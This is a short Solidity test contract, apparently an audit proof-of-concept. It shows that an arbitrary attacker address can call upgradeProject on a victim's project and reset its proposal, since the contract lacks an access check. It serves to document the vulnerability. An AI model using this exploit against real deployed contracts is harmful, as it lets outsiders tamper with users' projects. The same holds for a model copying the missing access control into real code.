// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_426_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = bytes32(uint256(0x1234));

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");

        (, bytes32 beforeProposal,) = blueprint.getProjectInfo(pid);
        assertTrue(beforeProposal != bytes32(0), "proposal not set");

        address attacker = address(0xBAD);
        _attacker(attacker);

        bool ok = _bypass(
            "anyoneCanUpgradeProject",
            address(blueprint),
            abi.encodeCall(blueprint.upgradeProject, (pid))
        );
        assertTrue(ok, "bypass failed");

        (, bytes32 afterProposal,) = blueprint.getProjectInfo(pid);
        assertEq(afterProposal, bytes32(0), "proposal not reset");
    }
}
